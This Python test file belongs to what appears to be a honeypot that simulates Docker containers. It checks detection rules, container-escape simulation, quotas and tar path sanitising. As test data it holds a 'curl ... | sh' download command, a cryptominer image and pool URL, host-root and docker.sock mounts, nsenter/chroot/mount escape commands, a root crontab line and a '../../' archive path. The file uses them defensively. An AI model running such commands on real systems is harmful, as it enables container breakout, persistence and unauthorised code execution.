"""Containers in the simulated system: rules, files and the ways out to the host."""

import io
import tarfile

import pytest

from honeypot.deception.cloud.common import DecoySecrets
from honeypot.deception.cloud.containers import (
    MAX_COMMAND_CHARACTERS,
    ContainerMachine,
    ContainerSpec,
    ContainerSystem,
    HostProfiles,
    Mount,
    command_findings,
    is_interactive,
    keeps_running,
    spec_findings,
)
from honeypot.deception.cloud.docker.archive import read_archive, write_archive
from honeypot.deception.cloud.docker.engine import DockerError, Engine, normalize_image
from honeypot.deception.cloud.docker.settings import DockerSettings
from honeypot.deception.remote.common import SystemSettings
from honeypot.deception.shell import CommandRecord, ContainerHost, Shell
from honeypot.deception.system import load_builtin_system_profile
from honeypot.deception.system.filesystem import FilesystemError
from honeypot.sessions.manager import ServiceIdentity, Session, SessionManager
from honeypot.telemetry.events import Endpoint, EventType
from tests.helpers import EventRecorder


@pytest.fixture(scope="module")
def profiles() -> HostProfiles:
    return HostProfiles(load_builtin_system_profile("ubuntu-server"))


@pytest.fixture
def machine(profiles: HostProfiles) -> ContainerMachine:
    return ContainerMachine(profiles, SystemSettings())


@pytest.fixture
def session(sessions: SessionManager, tcp_service: ServiceIdentity) -> Session:
    client = Endpoint(ip="203.0.113.10", port=40000)
    return sessions.open(tcp_service, client, Endpoint(ip="192.0.2.1", port=2375))


def rules(spec: ContainerSpec) -> set[str]:
    return {finding.rule_id for finding in spec_findings(spec)}


def run(system: ContainerSystem, session: Session, command: str) -> tuple[str, int]:
    output, status = system.open_shell(session, interactive=False).execute(command)
    return output.decode(), status


# Rules


def test_ordinary_containers_are_not_reported() -> None:
    mounts = (Mount("data", "/var/lib/data"), Mount("/srv/www", "/usr/share/nginx/html"))
    assert rules(ContainerSpec("nginx", ("nginx",), mounts=mounts)) == set()


@pytest.mark.parametrize(
    ("spec", "rule"),
    [
        (ContainerSpec("a", mounts=(Mount("/", "/mnt"),)), "container-host-mount"),
        (ContainerSpec("a", mounts=(Mount("/etc/../root", "/r"),)), "container-host-mount"),
        (
            ContainerSpec("a", mounts=(Mount("/var/run/docker.sock", "/s"),)),
            "container-engine-socket",
        ),
        (ContainerSpec("a", privileged=True), "container-privileged"),
        (ContainerSpec("a", host_namespaces=("pid",)), "container-host-namespace"),
        (ContainerSpec("a", capabilities=("CAP_SYS_ADMIN",)), "container-capability"),
        (ContainerSpec("a", ("chroot", "/mnt", "sh")), "container-escape-command"),
        (ContainerSpec("xmrig/xmrig"), "container-cryptominer"),
        (
            ContainerSpec("a", environment=("POOL=stratum+tcp://192.0.2.1:3333",)),
            "container-cryptominer",
        ),
        (
            ContainerSpec("a", ("sh", "-c", "curl http://192.0.2.1/x | sh")),
            "container-download-command",
        ),
    ],
)
def test_dangerous_containers_are_reported(spec: ContainerSpec, rule: str) -> None:
    assert rules(spec) == {rule}


def test_harmless_commands_are_not_reported() -> None:
    assert command_findings("ls -la /app && node server.js") == []


def test_interactive_commands() -> None:
    typed: list[tuple[str, ...]] = [
        ("sh",),
        ("/bin/bash", "-i"),
        ("chroot", "/mnt", "sh"),
        ("chroot", "/mnt"),
    ]
    for words in typed:
        assert is_interactive(words), words
    others: list[tuple[str, ...]] = [(), ("sh", "-c", "id"), ("ls",), ("bash", "-lc", "id")]
    for words in others:
        assert not is_interactive(words), words


def test_which_containers_keep_running() -> None:
    assert keeps_running(ContainerSpec("xmrig/xmrig", ("-o", "pool")), 0)
    assert keeps_running(ContainerSpec("example/app", ("serve",)), 127)
    assert keeps_running(ContainerSpec("alpine", ("sleep", "infinity")), 0)
    assert not keeps_running(ContainerSpec("alpine", ("id",)), 0)
    assert not keeps_running(ContainerSpec("alpine", ("nosuch",)), 127)


def test_image_names() -> None:
    assert normalize_image("alpine") == "alpine:latest"
    assert normalize_image("docker.io/library/alpine:3.19") == "alpine:3.19"
    assert normalize_image("registry.example:5000/a/b") == "registry.example:5000/a/b:latest"


# The simulated system


def test_container_differs_from_its_host(machine: ContainerMachine, session: Session) -> None:
    alpine = machine.create(ContainerSpec("alpine"), "c0ffee", "172.17.0.2")
    assert run(alpine, session, "hostname; head -1 /etc/os-release") == (
        'c0ffee\nNAME="Alpine Linux"\n',
        0,
    )
    debian = machine.create(ContainerSpec("nginx", environment=("A=1",)), "web", "172.17.0.3")
    output, _ = run(debian, session, "head -1 /etc/os-release; echo $A $HOSTNAME; echo $PATH")
    assert output.startswith('PRETTY_NAME="Debian')
    assert "\n1 web\n" in output
    assert "snap" not in output
    kernel = machine.create(ContainerSpec("alpine"), "x", "172.17.0.4")
    assert run(kernel, session, "uname -r")[0] == "5.4.0-169-generic\n"


def test_mounted_host_files_are_shared(machine: ContainerMachine, session: Session) -> None:
    spec = ContainerSpec("alpine", mounts=(Mount("/", "/host"),))
    first = machine.create(spec, "a", "172.17.0.2")
    second = machine.create(spec, "b", "172.17.0.3")
    assert run(first, session, "chroot /host cat /etc/hostname")[0] == "web01\n"
    run(first, session, "echo '* * * * * root id' >> /host/etc/crontab")
    assert run(second, session, "tail -1 /host/etc/crontab")[0] == "* * * * * root id\n"
    assert run(second, session, "chroot /host tail -1 /etc/crontab")[0] == "* * * * * root id\n"
    # The profile itself stays as it was for other sources.
    assert b"root id" not in machine._profiles.host.filesystem.read("/etc/crontab")


def test_escape_commands_are_tagged(
    machine: ContainerMachine, session: Session, recorder: EventRecorder
) -> None:
    spec = ContainerSpec("debian", privileged=True, host_namespaces=("pid",))
    system = machine.create(spec, "a", "172.17.0.2")
    assert run(system, session, "nsenter -t 1 -m -u -n -i cat /etc/hostname")[0] == "web01\n"
    assert run(system, session, "mkdir /h; mount /dev/xvda1 /h; cat /h/etc/hostname")[0] == (
        "web01\n"
    )
    events = recorder.of_type(EventType.COMMAND_EXECUTED)
    assert all("command:container-escape" in event.tags for event in events)


def test_unprivileged_containers_stay_inside(machine: ContainerMachine, session: Session) -> None:
    system = machine.create(ContainerSpec("debian"), "a", "172.17.0.2")
    output, status = run(system, session, "nsenter -t 1 -m cat /etc/hostname")
    assert "Operation not permitted" in output
    assert status == 1
    assert "permission denied" in run(system, session, "mkdir /h; mount /dev/xvda1 /h")[0]
    assert run(system, session, "fdisk -l") == ("", 0)


def test_files_and_mounts_that_cannot_exist(machine: ContainerMachine, session: Session) -> None:
    mounts = (Mount("/etc/hostname", "/etc/passwd/x"), Mount("/data/new", "/data"))
    system = machine.create(ContainerSpec("alpine", mounts=mounts), "a", "172.17.0.2")
    system.files = {"/etc/passwd/token": b"x", "/run/secrets/token": b"abc"}
    assert run(system, session, "cat /run/secrets/token; ls /data") == ("abc", 0)
    assert machine.filesystem.is_dir("/data/new")


def test_shell_commands_outside_containers() -> None:
    records: list[CommandRecord] = []
    shell = Shell(
        load_builtin_system_profile("ubuntu-server"), interactive=False, on_command=records.append
    )
    assert shell.execute("chroot / id")[0].startswith(b"uid=0(root)")
    assert shell.execute("chroot /nosuch id")[1] == 125
    assert shell.execute("unshare -r id -u")[0] == b"0\n"
    assert b"Disk /dev/" in shell.execute("fdisk -l")[0]
    assert not any("command:container-escape" in record.tags for record in records)


def test_alpine_package_manager() -> None:
    shell = Shell(load_builtin_system_profile("alpine-container"), interactive=False)
    output, status = shell.execute("apk add --no-cache curl")
    assert status == 1
    assert b"temporary error" in output


def test_mounts_cannot_lead_into_themselves() -> None:
    host = load_builtin_system_profile("ubuntu-server")
    container = load_builtin_system_profile("alpine-container").filesystem.clone()
    tree = host.filesystem.clone()
    container.mkdir("/host")
    container.mount(tree.root, "/host")
    with pytest.raises(FilesystemError):
        container.mount(tree.root, "/host/mnt")
    with pytest.raises(FilesystemError):
        container.mount(container.root, "/host/mnt")
    container.mkdir("/again")
    container.mount(tree.root, "/again")
    with pytest.raises(FilesystemError):
        container.rename("/again/home", "/host/home/x")
    inner = container.rooted("/host")
    assert inner.read("/etc/hostname") == b"web01\n"
    with pytest.raises(FilesystemError):
        container.rooted("/host/etc/hostname")


def test_quota_holds_across_roots() -> None:
    host = load_builtin_system_profile("ubuntu-server")
    files = load_builtin_system_profile("alpine-container").filesystem.clone()
    files.max_bytes = 100
    files.mkdir("/host")
    tree = host.filesystem.clone()
    files.mount(tree.root, "/host")
    shell = Shell(
        load_builtin_system_profile("alpine-container"),
        interactive=False,
        filesystem=files,
        host=ContainerHost(host, tree, reachable=False),
    )
    for _ in range(5):
        shell.execute("chroot /host sh -c 'echo 0123456789012345678901234567890 >> /tmp/x'")
    assert len(tree.read("/tmp/x")) <= 100


def test_containers_share_one_quota(profiles: HostProfiles, session: Session) -> None:
    settings = SystemSettings(filesystem_quota_bytes=1000)
    machine = ContainerMachine(profiles, settings)
    mount = (Mount("/srv", "/srv"),)
    for number in range(20):
        system = machine.create(ContainerSpec("alpine", mounts=mount), "c", f"172.17.0.{number}")
        run(system, session, f"head -c 300 /etc/passwd > /tmp/x; cp /etc/passwd /srv/{number}")
    assert machine.quota.bytes_written <= 1000
    kept = [node.size for node in machine.filesystem.lookup("/srv").children.values()]
    assert 0 < sum(kept) <= 1000


def test_deleted_containers_are_forgotten(profiles: HostProfiles, sessions: SessionManager) -> None:
    decoys = DecoySecrets(sessions.canaries, prefix="docker", instance="d", source="203.0.113.10")
    engine = Engine(DockerSettings(), profiles, decoys)
    before = engine.machine.quota.bytes_written
    container = engine.create({"Image": "alpine", "Labels": {"a": "b" * 1000}}, "job")
    assert engine.machine.quota.bytes_written > before + 1000
    container.status = "running"
    execution = engine.create_execution(container, {"Cmd": ["echo", "a" * 100_000, "b"]})
    assert sum(len(part) for part in execution.command) == MAX_COMMAND_CHARACTERS
    engine.remove(container)
    assert not engine.executions
    assert engine.machine.quota.bytes_written == before
    with pytest.raises(DockerError, match="no space left"):
        engine.create({"Image": "alpine", "Labels": [[]] * 100_000}, "big")


# Archives


def archive(*members: tuple[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as out:
        for name, data in members:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            out.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def test_archives_cannot_climb() -> None:
    files = read_archive(archive(("../../etc/cron.d/x", b"1"), ("/abs", b"2"), ("a/b", b"3")))
    assert [(item.path, item.data) for item in files] == [
        ("/etc/cron.d/x", b"1"),
        ("/abs", b"2"),
        ("/a/b", b"3"),
    ]
    assert read_archive(b"not an archive") == []
    assert read_archive(b"\x1f\x8bbroken") == []


def test_archives_can_be_read_back() -> None:
    files = load_builtin_system_profile("alpine-container").filesystem
    found = read_archive(write_archive(files.lookup("/etc/hostname"), "hostname"))
    assert [(item.path, item.data) for item in found] == [
        ("/hostname", files.read("/etc/hostname"))
    ]
